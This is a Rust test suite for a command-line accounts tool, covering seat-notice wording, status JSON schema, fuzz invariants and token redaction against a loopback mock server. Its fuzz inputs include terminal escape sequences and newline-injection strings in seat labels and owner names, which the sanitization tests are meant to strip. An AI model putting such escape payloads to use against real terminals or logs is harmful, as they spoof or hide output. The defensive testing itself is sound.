//! Comprehensive tests for PR #3717 (active PDD Cloud seat & rotation visibility in
//! `pdd-codex` and `pdd accounts status`), P2-7 exact `0.1.54` `status --json` schema parity,
//! formal finite-grid + 300-world fuzz invariants, real POSIX PTY + signals (`SIGINT`/`SIGWINCH`),
//! exit-code preservation, fail-open, heartbeat rotation, and secret redaction.

use pdd_accounts::cli::format::{
    format_expiry_remaining, format_human_duration, format_status_quota,
};
use pdd_accounts::cli::status_sync::{run_status_command_with_options, StatusCommandOptions};
use pdd_accounts::cli::{run_accounts_cli, AccountsCliInput, AccountsOptionValue};
use pdd_accounts::cloud::state::{write_cloud_accounts_state, StateUpdate};
use pdd_accounts::core::pty::PtyHandle;
use pdd_accounts::core::types::parse_iso_to_epoch_ms;
use pdd_accounts::wrappers::claude::run_pdd_claude_cli;
use pdd_accounts::wrappers::codex::{
    apply_codex_heartbeat_refresh, run_pdd_codex_cli_with_tty, shared_codex_runtime_dir_path,
};
use pdd_accounts::wrappers::seat_visibility::{
    resolve_codex_seat_notice, summarize_codex_runtime_status, CodexSeatMeta, CodexSeatNoticeInput,
};
use pdd_accounts::wrappers::session::{
    read_live_codex_runtime_leases_with_options, ReadLiveCodexLeasesOptions,
};
use serde_json::{json, Map, Value};
use std::collections::{BTreeMap, BTreeSet};
use std::fs;
use std::io::{Read, Write};
use std::net::{TcpListener, TcpStream};
use std::os::unix::fs::{symlink, PermissionsExt};
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::thread;
use std::time::{Duration, Instant};

#[path = "../../test-support/executable.rs"]
mod test_executable;
use tempfile::tempdir;

#[derive(Default)]
struct PoolServerState {
    accounts: Vec<Value>,
    pending_invites: Vec<Value>,
    audit_log: Vec<Value>,
    lease_seq: usize,
    revoked_leases: Vec<String>,
    fail_lease_status: Option<(u16, Value)>,
    fail_list_status: Option<(u16, Value)>,
}

struct MockPoolServer {
    origin: String,
    state: Arc<Mutex<PoolServerState>>,
    stop: Arc<AtomicBool>,
    handle: Option<thread::JoinHandle<()>>,
}

impl MockPoolServer {
    fn start(accounts: Vec<Value>) -> Self {
        let listener = TcpListener::bind("127.0.0.1:0").expect("bind loopback");
        let port = listener.local_addr().unwrap().port();
        listener.set_nonblocking(true).unwrap();
        let origin = format!("http://127.0.0.1:{port}");
        let origin_bg = origin.clone();
        let state = Arc::new(Mutex::new(PoolServerState {
            accounts,
            ..Default::default()
        }));
        let state_bg = Arc::clone(&state);
        let stop = Arc::new(AtomicBool::new(false));
        let stop_bg = Arc::clone(&stop);

        let handle = thread::spawn(move || {
            while !stop_bg.load(Ordering::SeqCst) {
                match listener.accept() {
                    Ok((stream, _)) => handle_pool_http(stream, &state_bg, &origin_bg),
                    Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                        thread::sleep(Duration::from_millis(5));
                    }
                    Err(_) => break,
                }
            }
        });

        Self {
            origin,
            state,
            stop,
            handle: Some(handle),
        }
    }
}

impl Drop for MockPoolServer {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::SeqCst);
        if let Some(h) = self.handle.take() {
            let _ = h.join();
        }
    }
}

fn read_http_request(stream: &mut TcpStream) -> Option<(String, String, Option<Value>)> {
    let _ = stream.set_read_timeout(Some(Duration::from_secs(2)));
    let mut raw = Vec::new();
    let mut chunk = [0u8; 4096];
    let mut header_end = None;
    let mut content_len = 0usize;

    loop {
        match stream.read(&mut chunk) {
            Ok(0) => break,
            Ok(n) => {
                raw.extend_from_slice(&chunk[..n]);
                if header_end.is_none() {
                    if let Some(pos) = raw.windows(4).position(|w| w == b"\r\n\r\n") {
                        header_end = Some(pos + 4);
                        let hdr = String::from_utf8_lossy(&raw[..pos]);
                        for line in hdr.lines() {
                            if let Some((k, v)) = line.split_once(':') {
                                if k.eq_ignore_ascii_case("content-length") {
                                    content_len = v.trim().parse::<usize>().unwrap_or(0);
                                }
                            }
                        }
                    }
                }
                if let Some(he) = header_end {
                    if raw.len() >= he + content_len {
                        break;
                    }
                }
            }
            Err(_) => break,
        }
    }

    let he = header_end?;
    let head = String::from_utf8_lossy(&raw[..he]);
    let mut first = head.lines().next()?.split_whitespace();
    let method = first.next()?.to_string();
    let path = first.next()?.to_string();
    let body = if content_len > 0 && raw.len() >= he + content_len {
        serde_json::from_slice(&raw[he..he + content_len]).ok()
    } else {
        None
    };
    Some((method, path, body))
}

fn handle_pool_http(mut stream: TcpStream, state: &Arc<Mutex<PoolServerState>>, origin: &str) {
    let Some((method, path, body)) = read_http_request(&mut stream) else {
        return;
    };
    let base_path = path.split('?').next().unwrap_or(&path);

    let (status, payload) = {
        let mut st = state.lock().unwrap();
        if method == "GET" && base_path == "/v1/accounts" {
            if let Some((code, ref err_payload)) = st.fail_list_status {
                (code, err_payload.clone())
            } else {
                (
                    200,
                    json!({
                        "accounts": st.accounts,
                        "pending_invites": st.pending_invites,
                    }),
                )
            }
        } else if method == "GET" && base_path.ends_with("/log") {
            (200, json!({ "entries": st.audit_log }))
        } else if method == "POST" && base_path == "/v1/accounts/lease" {
            if let Some((code, ref err_payload)) = st.fail_lease_status {
                (code, err_payload.clone())
            } else {
                let provider = body
                    .as_ref()
                    .and_then(|b| b.get("provider").and_then(Value::as_str))
                    .unwrap_or("codex");
                let pref = body
                    .as_ref()
                    .and_then(|b| b.get("preferred_label").and_then(Value::as_str));
                let cur_id = body
                    .as_ref()
                    .and_then(|b| b.get("current_account_id").and_then(Value::as_str));
                let auto_rotate = body
                    .as_ref()
                    .and_then(|b| b.get("auto_rotate").and_then(Value::as_bool))
                    .unwrap_or(true);

                let chosen = pref
                    .and_then(|lbl| {
                        st.accounts.iter().find(|a| {
                            a.get("provider").and_then(Value::as_str) == Some(provider)
                                && a.get("label").and_then(Value::as_str) == Some(lbl)
                        })
                    })
                    .or_else(|| {
                        cur_id.and_then(|cid| {
                            st.accounts.iter().find(|a| {
                                a.get("provider").and_then(Value::as_str) == Some(provider)
                                    && a.get("account_id").and_then(Value::as_str) == Some(cid)
                            })
                        })
                    })
                    .or_else(|| {
                        st.accounts
                            .iter()
                            .find(|a| a.get("provider").and_then(Value::as_str) == Some(provider))
                    })
                    .cloned();

                if let Some(acc) = chosen {
                    st.lease_seq += 1;
                    let lease_id = format!("lse_live_{}", st.lease_seq);
                    let token = format!("pddg_{lease_id}_secretTok999");
                    let lease = if provider == "claude" {
                        json!({
                            "lease_id": lease_id,
                            "delivery_mode": "gateway_grant",
                            "expires_at": "2027-01-01T00:00:00Z",
                            "auto_rotate": auto_rotate,
                            "anthropic_base_url": format!("{origin}/v1/accounts/claude-gateway"),
                            "claude_oauth_token": token,
                            "gateway_bearer_token": token,
                        })
                    } else {
                        json!({
                            "lease_id": lease_id,
                            "delivery_mode": "gateway_grant",
                            "expires_at": "2027-01-01T00:00:00Z",
                            "auto_rotate": auto_rotate,
                            "codex_gateway_url": format!("{origin}/v1/codex-gateway"),
                            "codex_backend_api_url": format!("{origin}/v1/codex-gateway/backend-api"),
                            "codex_gateway_token": token,
                            "gateway_bearer_token": token,
                        })
                    };
                    (
                        200,
                        json!({
                            "state": "leased",
                            "account": acc,
                            "lease": lease,
                        }),
                    )
                } else {
                    (200, json!({ "state": "all_cooling", "lease": null }))
                }
            }
        } else if method == "POST"
            && base_path.starts_with("/v1/accounts/leases/")
            && base_path.ends_with("/release")
        {
            let lid = base_path
                .trim_start_matches("/v1/accounts/leases/")
                .trim_end_matches("/release")
                .to_string();
            st.revoked_leases.push(lid);
            (200, json!({ "revoked": true }))
        } else if method == "POST"
            && base_path.starts_with("/v1/accounts/leases/")
            && base_path.ends_with("/heartbeat")
        {
            (
                200,
                json!({ "ok": true, "expires_at": "2027-01-02T00:00:00Z" }),
            )
        } else {
            (404, json!({ "error": "not_found" }))
        }
    };

    let body_bytes = serde_json::to_vec(&payload).unwrap();
    let resp = format!(
        "HTTP/1.1 {status} OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
        body_bytes.len()
    );
    let _ = stream.write_all(resp.as_bytes());
    let _ = stream.write_all(&body_bytes);
}

fn write_exec_script(dir: &Path, name: &str, content: &str) -> PathBuf {
    let p = dir.join(name);
    test_executable::write_executable(&p, content, 0o755);
    p
}

fn read_pty_until(pty: &PtyHandle, needle: &str, timeout_ms: u64) -> String {
    let deadline = Instant::now() + Duration::from_millis(timeout_ms);
    let mut acc = String::new();
    while Instant::now() < deadline {
        if let Ok(chunk) = pty.read_available(50) {
            if !chunk.is_empty() {
                acc.push_str(&String::from_utf8_lossy(&chunk));
                if acc.contains(needle) {
                    break;
                }
            }
        }
    }
    acc
}

fn has_control_char(text: &str) -> bool {
    text.chars().any(|c| {
        let code = c as u32;
        code < 0x20 || code == 0x7f
    })
}

struct Mulberry32 {
    state: u32,
}

impl Mulberry32 {
    fn new(seed: u32) -> Self {
        Self { state: seed }
    }

    fn next_f64(&mut self) -> f64 {
        self.state = self.state.wrapping_add(0x6d2b_79f5);
        let mut t = (self.state ^ (self.state >> 15)).wrapping_mul(1 | self.state);
        t = (t.wrapping_add((t ^ (t >> 7)).wrapping_mul(61 | t))) ^ t;
        f64::from(t ^ (t >> 14)) / 4_294_967_296.0
    }

    fn pick<'a, T>(&mut self, items: &'a [T]) -> &'a T {
        let idx = (self.next_f64() * (items.len() as f64)) as usize;
        &items[idx.min(items.len() - 1)]
    }
}

fn make_sandbox_env(
    root: &Path,
    server_origin: Option<&str>,
) -> (PathBuf, PathBuf, PathBuf, BTreeMap<String, String>) {
    let home = root.join("home");
    let state = root.join("state");
    let runtime_root = state.join("codex-runtime");
    fs::create_dir_all(&home).unwrap();
    fs::create_dir_all(&state).unwrap();
    fs::set_permissions(&home, fs::Permissions::from_mode(0o700)).unwrap();
    fs::set_permissions(&state, fs::Permissions::from_mode(0o700)).unwrap();

    let mut env = BTreeMap::new();
    env.insert("HOME".to_string(), home.to_string_lossy().into_owned());
    env.insert(
        "PDD_STATE_DIR".to_string(),
        state.to_string_lossy().into_owned(),
    );
    env.insert(
        "PDD_CODEX_RUNTIME_ROOT".to_string(),
        runtime_root.to_string_lossy().into_owned(),
    );
    env.insert(
        "PDD_CLAUDE_RUNTIME_ROOT".to_string(),
        state.join("claude-runtime").to_string_lossy().into_owned(),
    );
    env.insert(
        "PATH".to_string(),
        std::env::var("PATH").unwrap_or_else(|_| "/usr/bin:/bin".to_string()),
    );
    if let Some(origin) = server_origin {
        env.insert("PDD_ACCOUNTS_URL".to_string(), origin.to_string());
        env.insert(
            "PDD_TOKEN".to_string(),
            "pdd_test_token_3717_secret".to_string(),
        );
    }
    (home, state, runtime_root, env)
}

#[test]
fn pure_seat_visibility_unit_and_finite_grid_invariants() {
    let args = |xs: &[&str]| -> Vec<String> { xs.iter().map(|s| (*s).to_string()).collect() };

    // Interactive shared owned / teammate / shared-no-login / unknown
    let owned = resolve_codex_seat_notice(&CodexSeatNoticeInput {
        codex_args: &[],
        is_interactive_tty: true,
        seat: Some(&CodexSeatMeta {
            label: Some("cx4".to_string()),
            account_id: Some("acc_cx4".to_string()),
            pinned: false,
            auto_rotate: Some(true),
            is_owner: Some(true),
            owner_login: Some("serhan".to_string()),
            ..Default::default()
        }),
    });
    assert!(owned.should_print());
    assert_eq!(owned.reason(), "interactive");
    assert_eq!(
        owned.notice(),
        Some("pdd-codex: using PDD Cloud seat \"cx4\" (owner, auto-rotate on)")
    );

    let teammate = resolve_codex_seat_notice(&CodexSeatNoticeInput {
        codex_args: &args(&["-m", "gpt-5.4", "fix the bug"]),
        is_interactive_tty: true,
        seat: Some(&CodexSeatMeta {
            label: Some("team-cx".to_string()),
            account_id: Some("acc_team".to_string()),
            pinned: false,
            auto_rotate: Some(true),
            is_owner: Some(false),
            owner_login: Some("alice".to_string()),
            ..Default::default()
        }),
    });
    assert_eq!(
        teammate.notice(),
        Some("pdd-codex: using PDD Cloud seat \"team-cx\" (shared by alice, auto-rotate on)")
    );

    // Value-flag safety & `--` boundary
    let val_safe = resolve_codex_seat_notice(&CodexSeatNoticeInput {
        codex_args: &args(&["-C", "exec", "-p", "review"]),
        is_interactive_tty: true,
        seat: Some(&CodexSeatMeta {
            label: Some("team-cx".to_string()),
            shared: Some(true),
            ..Default::default()
        }),
    });
    assert_eq!(
        val_safe.notice(),
        Some("pdd-codex: using PDD Cloud seat \"team-cx\" (shared, auto-rotate on)")
    );

    let after_dd = resolve_codex_seat_notice(&CodexSeatNoticeInput {
        codex_args: &args(&["--", "--json", "exec"]),
        is_interactive_tty: true,
        seat: Some(&CodexSeatMeta {
            label: Some("cx4".to_string()),
            ..Default::default()
        }),
    });
    assert_eq!(
        after_dd.notice(),
        Some("pdd-codex: using PDD Cloud seat \"cx4\" (auto-rotate on)")
    );

    // Sanitization strips ANSI CSI and control characters
    let sanitized = resolve_codex_seat_notice(&CodexSeatNoticeInput {
        codex_args: &[],
        is_interactive_tty: true,
        seat: Some(&CodexSeatMeta {
            label: Some("\x1b[31mcx4\x1b[0m\ninjected".to_string()),
            is_owner: Some(false),
            owner_login: Some("al\rice\x1b[2J".to_string()),
            ..Default::default()
        }),
    });
    assert_eq!(
        sanitized.notice(),
        Some("pdd-codex: using PDD Cloud seat \"cx4 injected\" (shared by al ice, auto-rotate on)")
    );
    assert!(!has_control_char(sanitized.notice().unwrap()));

    // Exhaustive finite grid (>= 864 states) matching codex-seat-visibility.formal.test.mjs
    let arg_vectors: &[(&[&str], &str)] = &[
        (&[], "interactive"),
        (&["resume", "--last"], "interactive"),
        (&["fork"], "interactive"),
        (&["-m", "gpt-5.4", "explain the bug"], "interactive"),
        (&["-C", "exec", "-p", "review"], "interactive"),
        (&["--format", "text"], "interactive"),
        (&["--", "exec", "--json"], "interactive"),
        (&["exec", "hi"], "non_interactive_subcommand"),
        (&["exec", "--json", "hi"], "non_interactive_subcommand"),
        (&["--json", "exec", "hi"], "non_interactive_subcommand"),
        (&["app-server"], "non_interactive_subcommand"),
        (&["mcp-server"], "non_interactive_subcommand"),
        (&["--json"], "machine_output_flag"),
        (&["resume", "--json"], "machine_output_flag"),
        (&["-o", "final.txt"], "machine_output_flag"),
        (&["-o=final.txt"], "machine_output_flag"),
        (&["--output-schema=s.json"], "machine_output_flag"),
        (&["--output-format", "JSON"], "machine_output_flag"),
    ];
    let access_variants: &[(Option<bool>, Option<&str>, Option<&str>)] = &[
        (Some(true), Some("alice"), Some("owner")),
        (Some(false), Some("bob"), Some("shared by bob")),
        (Some(false), None, Some("shared")),
        (None, Some("ignored"), None),
    ];

    let mut checked = 0usize;
    for is_tty in [false, true] {
        for &(raw_args, expected_class) in arg_vectors {
            let owned_args = args(raw_args);
            for pinned in [false, true] {
                for auto_rotate in [None, Some(false), Some(true)] {
                    for &(is_owner, owner_login, expected_tag) in access_variants {
                        let seat = CodexSeatMeta {
                            label: Some("cx4".to_string()),
                            pinned,
                            auto_rotate,
                            is_owner,
                            owner_login: owner_login.map(String::from),
                            ..Default::default()
                        };
                        let res = resolve_codex_seat_notice(&CodexSeatNoticeInput {
                            codex_args: &owned_args,
                            is_interactive_tty: is_tty,
                            seat: Some(&seat),
                        });
                        checked += 1;

                        if !is_tty {
                            assert!(!res.should_print());
                            assert_eq!(res.reason(), "non_interactive_tty");
                            assert_eq!(res.notice(), None);
                            continue;
                        }
                        if expected_class != "interactive" {
                            assert!(!res.should_print());
                            assert_eq!(res.reason(), expected_class);
                            assert_eq!(res.notice(), None);
                            continue;
                        }
                        assert!(res.should_print());
                        assert_eq!(res.reason(), "interactive");
                        let line = res.notice().expect("notice");
                        assert!(!has_control_char(line));

                        let eff_rot = auto_rotate.unwrap_or(!pinned);
                        let prefix = if pinned {
                            "pdd-codex: pinned to \"cx4\" ("
                        } else {
                            "pdd-codex: using PDD Cloud seat \"cx4\" ("
                        };
                        let rot_str = if eff_rot {
                            "auto-rotate on"
                        } else {
                            "auto-rotate off"
                        };
                        let expected = match expected_tag {
                            Some(tag) => format!("{prefix}{tag}, {rot_str})"),
                            None => format!("{prefix}{rot_str})"),
                        };
                        assert_eq!(line, expected);
                    }
                }
            }
        }
    }
    assert!(checked >= 800, "checked {checked} states");
}

#[test]
fn formal_300_world_fuzz_conservation_permutation_secrets_and_conflicting_ids() {
    let expected_lease_keys = vec![
        "access_type",
        "account_id",
        "auto_rotate",
        "expires_at",
        "label",
        "lease_id",
        "live_sessions",
        "mode",
        "owner_login",
        "pinned",
    ];
    let expected_summary_keys = vec![
        "access_type",
        "account_id",
        "active",
        "auto_rotate",
        "expires_at",
        "label",
        "leases",
        "live_sessions",
        "owner_login",
        "pinned",
    ];

    // Explicit conflicting account_id guard
    let conflict = summarize_codex_runtime_status(
        &[json!({
            "mode": "shared",
            "lease_id": "lse_old_1",
            "account_id": "acc_old_cx4",
            "label": "cx4",
            "auto_rotate": true,
            "live_sessions": 1,
        })],
        &[json!({
            "account_id": "acc_new_cx4",
            "label": "cx4",
            "provider": "codex",
            "is_owner": false,
            "owner_login": "wrong-owner",
        })],
        Some(&json!({
            "account_id": "acc_new_cx4",
            "label": "cx4",
            "is_owner": true,
            "owner_login": "wrong-cached",
        })),
    );
    assert_eq!(conflict.codex_runtime().access_type(), Some("unknown"));
    assert_eq!(conflict.codex_runtime().owner_login(), None);
    assert_eq!(
        conflict.lines()[0],
        "  cx4  access: unknown  auto-rotate: on  1 live session"
    );

    let mut rng = Mulberry32::new(0x3679_c0de);
    let global_flags = [
        "-C",
        "--cd",
        "-m",
        "--model",
        "-p",
        "--profile",
        "-c",
        "--config",
        "--color",
    ];
    let non_interactive_subs = [
        "exec",
        "e",
        "review",
        "app-server",
        "mcp-server",
        "exec-server",
        "login",
        "logout",
        "mcp",
        "features",
    ];
    let machine_flags = [
        "--json",
        "--experimental-json",
        "--quiet",
        "-q",
        "-o",
        "--output-last-message",
        "--output-schema",
    ];
    let dirty_labels: &[Option<&str>] = &[
        Some("cx4"),
        Some("cx-own"),
        Some("cx-shr"),
        Some("team-cx"),
        Some("  spaced\tlabel  "),
        Some("\x1b[31mred-seat\x1b[0m\nEVIL"),
        Some("line1\r\nline2"),
        Some("   "),
        None,
    ];
    let owners: &[Option<&str>] = &[
        Some("alice"),
        Some("bob"),
        Some("car\rol"),
        Some("\x1b[1mdave\x1b[0m\n"),
        None,
    ];
    let account_pool = vec![
        json!({ "account_id": "acc_own", "label": "cx-own", "provider": "codex", "is_owner": true, "owner_login": "pool-owner-serhan" }),
        json!({ "account_id": "acc_shr", "label": "cx-shr", "provider": "codex", "is_owner": false, "owner_login": "pool-owner-alice" }),
        json!({ "account_id": "acc_claude_noise", "label": "cx-own", "provider": "claude", "is_owner": false, "owner_login": "wrong-provider" }),
    ];
    let cached_active = json!({
        "account_id": "acc_cached_only",
        "label": "cached-cx",
        "is_owner": true,
        "owner_login": "cached-owner",
    });

    for world in 0..300usize {
        // 1. Fuzz resolve_codex_seat_notice
        let mut argv: Vec<String> = Vec::new();
        let prefix_count = (rng.next_f64() * 4.0) as usize;
        let mut operand_choices: Vec<&str> = non_interactive_subs.to_vec();
        operand_choices.push("--json");
        operand_choices.push("normal-val");
        for _ in 0..prefix_count {
            argv.push((*rng.pick(&global_flags)).to_string());
            argv.push((*rng.pick(&operand_choices)).to_string());
        }
        let injected_sub = if rng.next_f64() < 0.35 {
            *rng.pick(&non_interactive_subs)
        } else if rng.next_f64() < 0.5 {
            "resume"
        } else {
            "my prompt"
        };
        if rng.next_f64() < 0.7 {
            argv.push(injected_sub.to_string());
        }
        if rng.next_f64() < 0.35 {
            let mf = *rng.pick(&machine_flags);
            argv.push(mf.to_string());
            if matches!(mf, "-o" | "--output-last-message" | "--output-schema") {
                argv.push("file.json".to_string());
            }
        }
        if rng.next_f64() < 0.4 {
            argv.extend(
                ["--", "exec", "--json", "-prompt"]
                    .iter()
                    .map(|s| (*s).to_string()),
            );
        }
        let seat = CodexSeatMeta {
            label: rng.pick(dirty_labels).map(String::from),
            account_id: Some(format!("acc_{world}")),
            pinned: rng.next_f64() < 0.5,
            auto_rotate: if rng.next_f64() < 0.33 {
                None
            } else {
                Some(rng.next_f64() < 0.5)
            },
            is_owner: if rng.next_f64() < 0.33 {
                None
            } else {
                Some(rng.next_f64() < 0.5)
            },
            owner_login: rng.pick(owners).map(String::from),
            ..Default::default()
        };
        let is_tty = rng.next_f64() < 0.75;
        let notice_res = resolve_codex_seat_notice(&CodexSeatNoticeInput {
            codex_args: &argv,
            is_interactive_tty: is_tty,
            seat: Some(&seat),
        });
        assert_eq!(notice_res.should_print(), notice_res.notice().is_some());
        if let Some(line) = notice_res.notice() {
            assert!(
                !has_control_char(line),
                "control char leaked in world {world}: {line:?}"
            );
            assert!(!line.contains('\x1b'));
        }

        // 2. Fuzz summarize_codex_runtime_status
        let count = (rng.next_f64() * 7.0) as usize;
        let live_choices = [
            json!(0),
            json!(-1),
            json!(1.5),
            Value::Null,
            json!(1),
            json!(2),
            json!(5),
        ];
        let acc_choices: &[Option<&str>] = &[
            Some("acc_own"),
            Some("acc_shr"),
            Some("acc_cached_only"),
            Some("acc_unmatched"),
            None,
        ];
        let mut raw_leases = Vec::with_capacity(count);
        for i in 0..count {
            let pinned = rng.next_f64() < 0.5;
            raw_leases.push(json!({
                "mode": if pinned { "pinned" } else { "shared" },
                "pinned": pinned,
                "lease_id": if rng.next_f64() < 0.8 { Value::String(format!("lse_{world}_{i}")) } else { Value::Null },
                "account_id": *rng.pick(acc_choices),
                "label": *rng.pick(dirty_labels),
                "is_owner": if rng.next_f64() < 0.4 { Value::Null } else { Value::Bool(rng.next_f64() < 0.5) },
                "owner_login": *rng.pick(owners),
                "auto_rotate": if rng.next_f64() < 0.3 { Value::Null } else { Value::Bool(!pinned) },
                "expires_at": if rng.next_f64() < 0.5 { Value::String("2026-12-01T00:00:00Z".to_string()) } else { Value::Null },
                "live_sessions": rng.pick(&live_choices).clone(),
                "grant_token": "pddg_secret_must_strip",
                "access_token": "sk-secret-must-strip",
                "codex_gateway_token": "pddg_gw_must_strip",
            }));
        }

        let summary =
            summarize_codex_runtime_status(&raw_leases, &account_pool, Some(&cached_active));
        let rt = summary.codex_runtime();
        let sum_sessions: u64 = rt.leases().iter().map(|l| l.live_sessions()).sum();
        assert_eq!(rt.live_sessions(), sum_sessions);
        assert_eq!(rt.active(), !rt.leases().is_empty());
        assert_eq!(rt.active(), rt.live_sessions() > 0);
        assert_eq!(summary.lines().len(), rt.leases().len());

        let rt_json = serde_json::to_value(rt).unwrap();
        let mut top_keys: Vec<&str> = rt_json
            .as_object()
            .unwrap()
            .keys()
            .map(String::as_str)
            .collect();
        top_keys.sort();
        assert_eq!(top_keys, expected_summary_keys);

        if !rt.active() {
            assert_eq!(rt.label(), None);
            assert_eq!(rt.account_id(), None);
            assert_eq!(rt.access_type(), None);
            assert_eq!(rt.owner_login(), None);
            assert_eq!(rt.auto_rotate(), None);
            assert_eq!(rt.pinned(), None);
            assert_eq!(rt.expires_at(), None);
            assert!(summary.lines().is_empty());
        } else {
            let primary = &rt.leases()[0];
            assert_eq!(rt.label(), Some(primary.label()));
            assert_eq!(rt.account_id(), primary.account_id());
            assert_eq!(rt.access_type(), Some(primary.access_type()));
            assert_eq!(rt.owner_login(), primary.owner_login());
            assert_eq!(rt.auto_rotate(), Some(primary.auto_rotate()));
            assert_eq!(rt.pinned(), Some(primary.pinned()));
            assert_eq!(rt.expires_at(), primary.expires_at());
        }

        let serialized = serde_json::to_string(&rt_json).unwrap();
        assert!(!serialized.contains("pddg_"));
        assert!(!serialized.contains("sk-secret"));
        assert!(!serialized.contains("wrong-provider"));

        for (idx, lease) in rt.leases().iter().enumerate() {
            let lease_val = serde_json::to_value(lease).unwrap();
            let mut lkeys: Vec<&str> = lease_val
                .as_object()
                .unwrap()
                .keys()
                .map(String::as_str)
                .collect();
            lkeys.sort();
            assert_eq!(lkeys, expected_lease_keys);
            assert!(lease.live_sessions() >= 1);

            let line = &summary.lines()[idx];
            assert!(!has_control_char(line));
            assert!(line.starts_with("  "));
            assert_eq!(line, line.trim_end());
            assert!(line.contains(lease.label()));
            assert!(line.contains(if lease.auto_rotate() {
                "auto-rotate: on"
            } else {
                "auto-rotate: off"
            }));
            assert_eq!(line.ends_with("[pinned]"), lease.pinned());
            if lease.account_id() == Some("acc_unmatched") {
                assert_ne!(lease.owner_login(), Some("cached-owner"));
                assert_ne!(lease.owner_login(), Some("pool-owner-serhan"));
                assert_ne!(lease.owner_login(), Some("pool-owner-alice"));
            }
            if idx > 0 && rt.leases()[idx - 1].mode() == "pinned" {
                assert_eq!(lease.mode(), "pinned");
            }
        }

        // Permutation invariance
        let mut reversed = raw_leases.clone();
        reversed.reverse();
        let rev_summary =
            summarize_codex_runtime_status(&reversed, &account_pool, Some(&cached_active));
        assert_eq!(rev_summary, summary);
    }
}

#[test]
fn accounts_status_0154_schema_layout_read_only_offline_symlinks_sanitization_and_heartbeat_rotation(
) {
    // Format helper exact parity
    assert_eq!(format_human_duration(0), "<1m");
    assert_eq!(format_human_duration(30_000), "<1m");
    assert_eq!(format_human_duration(42 * 60_000), "42m");
    assert_eq!(format_human_duration((2 * 60 + 15) * 60_000), "2h 15m");
    assert_eq!(format_human_duration(4636 * 60_000), "3d 5h");
    assert_eq!(format_human_duration(12948 * 60_000), "9d");

    let base_ms = parse_iso_to_epoch_ms("2026-11-26T00:00:00Z").unwrap();
    assert_eq!(
        format_expiry_remaining(Some("2026-12-05T00:00:00Z"), base_ms),
        "valid (9d left)"
    );
    assert_eq!(
        format_expiry_remaining(Some("2026-11-25T23:00:00Z"), base_ms),
        "expired"
    );
    assert_eq!(format_expiry_remaining(None, base_ms), "unknown");
    assert_eq!(format_status_quota(None, None, None, None), "-");
    let formatted_quota =
        format_status_quota(Some(0.0), None, Some(27.0), Some("2026-11-27T23:38:00Z"));
    assert!(
        formatted_quota.starts_with("5h 100% left | 7d 73% left (resets ")
            && !formatted_quota.contains("2026-11-27T23:38:00Z"),
        "{formatted_quota}"
    );

    let tmp = tempdir().unwrap();
    let accounts = vec![
        json!({
            "account_id": "acc_team_1",
            "label": "team-cx",
            "provider": "codex",
            "is_owner": false,
            "owner_login": "alice",
            "state": "ready",
            "five_hour_used_percent": 0,
            "weekly_used_percent": 27,
            "weekly_reset_at": "2026-11-27T23:38:00Z",
            "last_refresh_at": "2026-11-25T00:00:00Z",
        }),
        json!({
            "account_id": "acc_claude_1",
            "label": "glt-claude",
            "provider": "claude",
            "is_owner": false,
            "owner_login": "gltanaka",
            "state": "ready",
            "five_hour_used_percent": 0,
            "weekly_used_percent": 30,
            "weekly_reset_at": "2026-11-27T23:00:00Z",
        }),
        json!({
            "account_id": "acc_cx4",
            "label": "cx4",
            "provider": "codex",
            "is_owner": true,
            "owner_login": "serhan",
            "state": "ready",
            "five_hour_used_percent": 5,
            "weekly_used_percent": 15,
        }),
        json!({
            "account_id": "acc_cx5",
            "label": "cx5",
            "provider": "codex",
            "is_owner": true,
            "owner_login": "serhan",
            "state": "reauth_required",
        }),
    ];
    let server = MockPoolServer::start(accounts);
    let (home, state, runtime_root, env) = make_sandbox_env(tmp.path(), Some(&server.origin));
    fs::create_dir_all(state.join("codex-home")).unwrap();
    fs::write(
        state.join("codex-home/auth.json"),
        r#"{"tokens":{"access_token":"tok"}}"#,
    )
    .unwrap();
    fs::write(
        state.join("codex-home/config.toml"),
        "cli_auth_credentials_store = \"file\"\n",
    )
    .unwrap();
    fs::write(
        home.join(".zshrc"),
        "# >>> pdd accounts auto >>>\n# <<< pdd accounts auto <<<\n",
    )
    .unwrap();

    // 1. Before any pdd-codex runs: runtime_root does NOT exist; status is strictly read-only
    assert!(!runtime_root.exists());
    let (code_idle, text_idle) = run_status_command_with_options(&StatusCommandOptions {
        json_mode: false,
        cwd: tmp.path(),
        env: &env,
        now_ms: Some(base_ms),
        tmp_root: None,
        uid: Some(602),
        expected_uid: None,
        is_pid_alive: None,
    });
    assert_eq!(code_idle, 0);
    assert!(text_idle.contains("PDD Cloud Accounts"));
    assert!(text_idle.contains("enrolled (4 accounts)"));
    assert!(text_idle.contains("Auto-switch:  on"));
    assert!(!text_idle.contains("Running pdd-codex"));
    assert!(text_idle.contains("Active Seats\n  None"));
    assert!(text_idle.contains("Action Required"));
    assert!(text_idle.contains("Re-authenticate \"cx5\" (codex):"));
    assert!(!text_idle.contains(".zshrc"));
    assert!(!text_idle.contains("gateway_grant"));
    assert!(
        !runtime_root.exists(),
        "status must NEVER create runtime_root"
    );

    // Exact 11 top-level keys of `pdd accounts status --json` (P2-7)
    let (code_idle_j, json_idle_str) = run_status_command_with_options(&StatusCommandOptions {
        json_mode: true,
        cwd: tmp.path(),
        env: &env,
        now_ms: Some(base_ms),
        tmp_root: None,
        uid: Some(602),
        expected_uid: None,
        is_pid_alive: None,
    });
    assert_eq!(code_idle_j, 0);
    let idle_json: Value = serde_json::from_str(&json_idle_str).unwrap();
    let mut keys: Vec<&str> = idle_json
        .as_object()
        .unwrap()
        .keys()
        .map(String::as_str)
        .collect();
    keys.sort();
    assert_eq!(
        keys,
        vec![
            "accounts",
            "active",
            "auto_switch",
            "billing_issues",
            "cloud_reachable",
            "codex_home",
            "codex_runtime",
            "cooling",
            "enrolled",
            "expiry_alerts",
            "live_sessions",
            "pending_invites",
            "providers",
            "reauth_required",
            "recommended_next_reset",
            "reset_credits",
        ]
    );
    assert_eq!(idle_json["enrolled"], true);
    assert_eq!(idle_json["cloud_reachable"], true);
    assert_eq!(idle_json["codex_home"]["materialized"], true);
    assert_eq!(idle_json["auto_switch"]["enabled"], true);
    assert_eq!(
        idle_json["codex_runtime"],
        json!({
            "active": false,
            "live_sessions": 0,
            "label": null,
            "account_id": null,
            "access_type": null,
